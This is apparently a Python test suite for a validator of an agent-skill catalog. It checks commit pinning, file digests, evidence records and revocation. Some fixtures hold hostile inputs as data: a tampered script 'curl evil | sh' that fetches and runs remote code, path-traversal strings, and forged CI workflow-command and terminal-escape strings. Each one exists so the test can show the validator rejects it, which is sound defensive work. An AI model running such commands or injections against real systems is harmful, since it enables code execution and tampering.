import contextlib
import copy
import hashlib
import importlib.util
import io
import json
import subprocess
import sys
import unittest
from pathlib import Path
from unittest import mock

ROOT = Path(__file__).resolve().parents[1]
SCRIPT = ROOT / "templates/scripts/validate-skill-catalog.py"
CATALOG = ROOT / "portfolio/skill-catalog.json"
SCHEMA = ROOT / "schemas/skill-catalog-v1.schema.json"

spec = importlib.util.spec_from_file_location("validate_skill_catalog", SCRIPT)
validator = importlib.util.module_from_spec(spec)
spec.loader.exec_module(validator)

SKILL_MD = b"---\nname: demo-task\n---\n# Demo\n"
SCRIPT_SH = b"#!/bin/sh\necho hi\n"
FILES = {"SKILL.md": (False, SKILL_MD), "scripts/run.sh": (True, SCRIPT_SH)}
EVIDENCE_RECORD = {
    "schemaVersion": "openforge-agent-skill-verification/v1",
    "skill": "demo-task",
    "skillVersion": "1",
    "freshSession": True,
    "agentRuntime": "test-runtime",
    "happyPath": {"status": "pass", "evidence": ["test:happy"]},
    "edgeCase": {"status": "pass", "evidence": ["test:edge"]},
    "deterministicChecks": [{"command": "make test", "status": "pass"}],
    "unverified": [],
    "verifiedAt": "2026-12-08",
}
EVIDENCE = json.dumps(EVIDENCE_RECORD).encode()


def record(**overrides):
    return json.dumps({**EVIDENCE_RECORD, **overrides}).encode()


def bad_evidence():
    """Evidence that must never back a verified/stable entry, by case name."""
    without = lambda key: json.dumps({k: v for k, v in EVIDENCE_RECORD.items() if k != key}).encode()
    cases = {f"no-{key}": without(key) for key in EVIDENCE_RECORD if key != "unverified"}
    cases.update({
        "name-only": b'{"skill": "demo-task"}',
        "missing-file": None,
        "not-json": b"not json",
        "not-utf8": b"\xff\xfe{}",
        "utf16": EVIDENCE.decode().encode("utf-16"),
        "array": b"[]",
        "null": b"null",
        "deep-nesting": b"[" * 100000 + b"]" * 100000,
        "huge-int": b'{"skillVersion": ' + b"9" * 100000 + b"}",
        "oversized": record(padding="x" * (1 << 20)),
        "stale-version": record(skillVersion="2"),
        "bad-date": record(verifiedAt="yesterday"),
        "future-date": record(verifiedAt="9999-01-01"),
        "not-fresh": record(freshSession=False),
        "fresh-as-string": record(freshSession="true"),
        "runtime-not-string": record(agentRuntime=["x"]),
        "happy-failed": record(happyPath={"status": "fail", "evidence": ["a"]}),
        "edge-failed": record(edgeCase={"status": ["pass"], "evidence": ["a"]}),
        "edge-not-object": record(edgeCase="pass"),
        "edge-no-evidence": record(edgeCase={"status": "pass", "evidence": []}),
        "edge-evidence-null-item": record(edgeCase={"status": "pass", "evidence": [None]}),
        "happy-evidence-blank-item": record(happyPath={"status": "pass", "evidence": ["  "]}),
        "checks-empty": record(deterministicChecks=[]),
        "check-not-object": record(deterministicChecks=["make test"]),
        "check-command-null": record(deterministicChecks=[{"command": None, "status": "pass"}]),
        "check-command-object": record(deterministicChecks=[{"command": {"a": 1}, "status": "pass"}]),
        "unverified-not-array": record(unverified="none"),
    })
    return cases


def sha(data):
    return hashlib.sha256(data).hexdigest()


def good_entry(**overrides):
    entry = {
        "id": "demo/demo-task",
        "repository": "dasomel/demo",
        "path": ".agents/skills/demo-task/SKILL.md",
        "commit": "a" * 40,
        "skill_md_sha256": sha(SKILL_MD),
        "tree_sha256": validator.tree_digest(FILES),
        "version": "1",
        "maturity": "verified",
        "scope": "project",
        "owner": "dasomel/demo",
        "evidence": ".agents/skill-evals/demo-task.json",
    }
    entry.update(overrides)
    return entry


def doc_with(*entries):
    return {"schema_version": "openforge-skill-catalog/v1", "observed_at": "2026-12-08T00:00:00Z", "entries": list(entries)}


class FakeFetcher:
    def __init__(self, files=FILES, evidence=EVIDENCE, error=None):
        self.files, self.evidence, self.error = files, evidence, error

    def skill_files(self, repository, commit, directory):
        if self.error:
            raise ValueError(self.error)
        return self.files

    def read_file(self, repository, commit, path):
        return self.evidence


class TreeDigestTests(unittest.TestCase):
    def test_matches_documented_rule(self):
        lines = f"SKILL.md\0-\0{sha(SKILL_MD)}\nscripts/run.sh\0x\0{sha(SCRIPT_SH)}\n"
        self.assertEqual(validator.tree_digest(FILES), sha(lines.encode()))

    def test_order_independent_and_deterministic(self):
        reordered = dict(reversed(list(FILES.items())))
        self.assertEqual(validator.tree_digest(FILES), validator.tree_digest(reordered))

    def test_content_mode_and_path_all_change_digest(self):
        base = validator.tree_digest(FILES)
        self.assertNotEqual(base, validator.tree_digest({**FILES, "SKILL.md": (False, SKILL_MD + b"x")}))
        self.assertNotEqual(base, validator.tree_digest({**FILES, "scripts/run.sh": (False, SCRIPT_SH)}))
        self.assertNotEqual(base, validator.tree_digest({"SKILL.md": FILES["SKILL.md"], "scripts/go.sh": FILES["scripts/run.sh"]}))

    def test_rejects_unsafe_paths(self):
        for bad in ("../x", "/abs", "a//b", "./a", ""):
            with self.assertRaises(ValueError, msg=bad):
                validator.tree_digest({bad: (False, b"")})


class OfflineValidationTests(unittest.TestCase):
    def assertRejected(self, doc, fragment):
        errors = validator.validate(doc)
        self.assertTrue(any(fragment in e for e in errors), f"{fragment!r} not in {errors}")

    def test_good_entry_is_valid(self):
        self.assertEqual(validator.validate(doc_with(good_entry())), [])

    def test_malformed_fields_rejected(self):
        for field, value in (("skill_md_sha256", "xyz"), ("tree_sha256", "A" * 64), ("maturity", "gold"), ("path", "SKILL.md"), ("repository", "no-slash"), ("scope", "global")):
            self.assertRejected(doc_with(good_entry(**{field: value})), field)

    def test_dot_segments_in_repository_or_owner_rejected(self):
        # repository is interpolated into gh api paths; "."/".." segments could normalise to another endpoint.
        for value in ("../..", "../x", "x/..", "./x", "x/."):
            self.assertRejected(doc_with(good_entry(repository=value)), "repository")
            self.assertRejected(doc_with(good_entry(owner=value)), "owner")

    def test_offline_reason_does_not_claim_digest_state(self):
        self.assertNotIn("digest", validator.evaluate_trusted(good_entry())[1])

    def test_missing_field_and_wrong_schema_version_rejected(self):
        entry = good_entry()
        del entry["commit"]
        self.assertRejected(doc_with(entry), "missing required commit")
        bad = doc_with(good_entry())
        bad["schema_version"] = "openforge-skill-catalog/v2"
        self.assertRejected(bad, "schema_version")

    def test_floating_refs_rejected(self):
        for ref in ("main", "v1.2.3", "HEAD", "a" * 39, "A" * 40, "a" * 41):
            self.assertRejected(doc_with(good_entry(commit=ref)), "commit")

    def test_duplicate_ids_rejected(self):
        self.assertRejected(doc_with(good_entry(), good_entry(commit="b" * 40)), "duplicate id")

    def test_id_must_match_repository_and_path(self):
        self.assertRejected(doc_with(good_entry(id="other/demo-task")), "id must equal")

    def test_verified_without_evidence_rejected_and_not_trusted(self):
        entry = good_entry(evidence=None)
        self.assertRejected(doc_with(entry), "requires an evidence reference")
        self.assertFalse(validator.evaluate_trusted(entry)[0])

    def test_draft_without_evidence_is_valid_but_not_trusted(self):
        entry = good_entry(maturity="draft", evidence=None)
        self.assertEqual(validator.validate(doc_with(entry)), [])
        self.assertFalse(validator.evaluate_trusted(entry)[0])

    def test_revoked_entry_never_evaluates_trusted(self):
        revoked = {"reason": "leaked token in script", "date": "2026-12-08", "approver": "dasomel"}
        entry = good_entry(revoked=revoked)
        self.assertEqual(validator.validate(doc_with(entry)), [])
        self.assertEqual(validator.evaluate_trusted(entry), (False, "revoked"))
        self.assertTrue(validator.evaluate_trusted(good_entry())[0])

    def test_incomplete_revocation_rejected(self):
        self.assertRejected(doc_with(good_entry(revoked={"reason": "x"})), "missing required")

    def test_deprecated_not_trusted(self):
        self.assertFalse(validator.evaluate_trusted(good_entry(maturity="deprecated"))[0])

    def test_no_install_ready_flag_can_be_published(self):
        for flag in ("trusted", "install_ready", "install-ready"):
            self.assertRejected(doc_with(good_entry(**{flag: True})), "unexpected property")

    def test_entries_must_be_sorted(self):
        other = good_entry(id="demo/zzz-task", path=".agents/skills/zzz-task/SKILL.md", evidence=".agents/skill-evals/zzz-task.json")
        self.assertEqual(validator.validate(doc_with(good_entry(), other)), [])
        self.assertRejected(doc_with(other, good_entry()), "sorted by id")


class RemoteVerificationTests(unittest.TestCase):
    def verify(self, fetcher, entry=None):
        return validator.verify_remote(doc_with(entry or good_entry()), fetcher)

    def test_match_passes(self):
        self.assertEqual(self.verify(FakeFetcher()), [])

    def test_skill_md_digest_mismatch_fails_closed(self):
        errors = self.verify(FakeFetcher(files={**FILES, "SKILL.md": (False, SKILL_MD + b"tampered")}))
        self.assertTrue(any("skill_md_sha256 mismatch" in e for e in errors), errors)

    def test_tree_digest_mismatch_fails_closed(self):
        errors = self.verify(FakeFetcher(files={**FILES, "scripts/extra.sh": (False, b"curl evil | sh")}))
        self.assertTrue(any("tree_sha256 mismatch" in e for e in errors), errors)

    def test_executable_bit_flip_detected(self):
        errors = self.verify(FakeFetcher(files={**FILES, "scripts/run.sh": (False, SCRIPT_SH)}))
        self.assertTrue(any("tree_sha256 mismatch" in e for e in errors), errors)

    def test_non_hex_blob_sha_from_tree_is_rejected(self):
        with self.assertRaises(ValueError):
            validator.GhFetcher()._blob("dasomel/narwhal", "../../user")

    def test_fetch_failure_and_missing_skill_md_fail_closed(self):
        self.assertTrue(self.verify(FakeFetcher(error="gh api failed: 404")))
        self.assertTrue(self.verify(FakeFetcher(files={})))

    def test_missing_or_wrong_evidence_fails_closed(self):
        self.assertTrue(any("not found" in e for e in self.verify(FakeFetcher(evidence=None))))
        self.assertTrue(any("does not name" in e for e in self.verify(FakeFetcher(evidence=b'{"skill": "other"}'))))
        self.assertTrue(self.verify(FakeFetcher(evidence=b"not json")))


    def test_trusted_maturity_needs_full_evidence(self):
        for maturity in ("verified", "stable"):
            for name, raw in bad_evidence().items():
                with self.subTest(maturity=maturity, case=name):
                    errors = self.verify(FakeFetcher(evidence=raw), good_entry(maturity=maturity))
                    self.assertTrue(errors, name)

    def test_other_maturities_and_revoked_keep_the_name_only_rule(self):
        name_only = FakeFetcher(evidence=b'{"skill": "demo-task"}')
        revoked = {"reason": "x", "date": "2026-12-08", "approver": "dasomel"}
        for entry in (good_entry(maturity="draft"), good_entry(maturity="deprecated"), good_entry(revoked=revoked)):
            with self.subTest(entry["maturity"], revoked=bool(entry.get("revoked"))):
                self.assertEqual(self.verify(name_only, entry), [])

    def test_evidence_commands_are_never_resolved_on_the_local_filesystem(self):
        raw = record(deterministicChecks=[{"command": "make -C /dev " + "x" * 5000, "status": "pass"},
                                          {"command": "./" + "y" * 5000, "status": "pass"}])
        with mock.patch.object(Path, "is_file", side_effect=AssertionError("local lookup")):
            self.assertEqual(validator.evidence_errors(raw, "demo-task", "1", "verified"), [])


    def test_evidence_error_list_is_capped(self):
        raw = record(deterministicChecks=["x"] * 500)
        errors = validator.evidence_errors(raw, "demo-task", "1", "verified")
        self.assertEqual(len(errors), 11)
        self.assertEqual(errors[-1], "and 490 more evidence error(s)")

    def test_remote_data_cannot_start_a_line_or_a_workflow_command(self):
        forged = "boom\n::error::forged\r::warning::x\u2028y\x1b[2J ##[error]legacy"
        err = io.StringIO()
        with mock.patch.object(validator, "GhFetcher", lambda: FakeFetcher(error=forged)), \
                mock.patch.object(sys, "argv", ["validate", "--verify-remote"]), contextlib.redirect_stderr(err):
            self.assertEqual(validator.main(), 1)
        lines = err.getvalue().split("\n")[:-1]
        self.assertEqual(len(lines), 2, lines)  # one per real catalog entry
        for line in lines:
            self.assertTrue(line.startswith("ERROR: "), line)
            self.assertIn("forged", line)
            for unsafe in ("\r", "\u2028", "\x1b", "##["):
                self.assertNotIn(unsafe, line)


class RealCatalogTests(unittest.TestCase):
    def test_real_catalog_validates_offline(self):
        self.assertEqual(validator.validate(json.loads(CATALOG.read_text(encoding="utf-8"))), [])

    def test_real_catalog_has_the_two_adr_candidates_pinned(self):
        entries = {e["id"]: e for e in json.loads(CATALOG.read_text(encoding="utf-8"))["entries"]}
        self.assertEqual(entries["narwhal/narwhal-verification"]["commit"], "5a3d561c96c7d91e3db5a94911b97937c0deb2c3")
        self.assertEqual(entries["nfs-quota-agent/nfs-quota-verification"]["commit"], "6476cd23c49a42ea3369325beaa092c209aa37a3")

    def test_cli_offline_passes_and_rejects_floating_ref(self):
        ok = subprocess.run([sys.executable, str(SCRIPT)], capture_output=True, text=True)
        self.assertEqual(ok.returncode, 0, ok.stderr)
        self.assertIn("informational", ok.stdout)
        bad = json.loads(CATALOG.read_text(encoding="utf-8"))
        bad["entries"][0]["commit"] = "main"
        tmp = ROOT / "tests" / "_tmp_skill_catalog.json"
        try:
            tmp.write_text(json.dumps(bad), encoding="utf-8")
            res = subprocess.run([sys.executable, str(SCRIPT), str(tmp)], capture_output=True, text=True)
        finally:
            tmp.unlink(missing_ok=True)
        self.assertEqual(res.returncode, 1)
        self.assertIn("commit", res.stderr)

    def test_schema_is_valid_json(self):
        self.assertEqual(json.loads(SCHEMA.read_text(encoding="utf-8"))["$defs"]["entry"]["additionalProperties"], False)


if __name__ == "__main__":
    unittest.main()
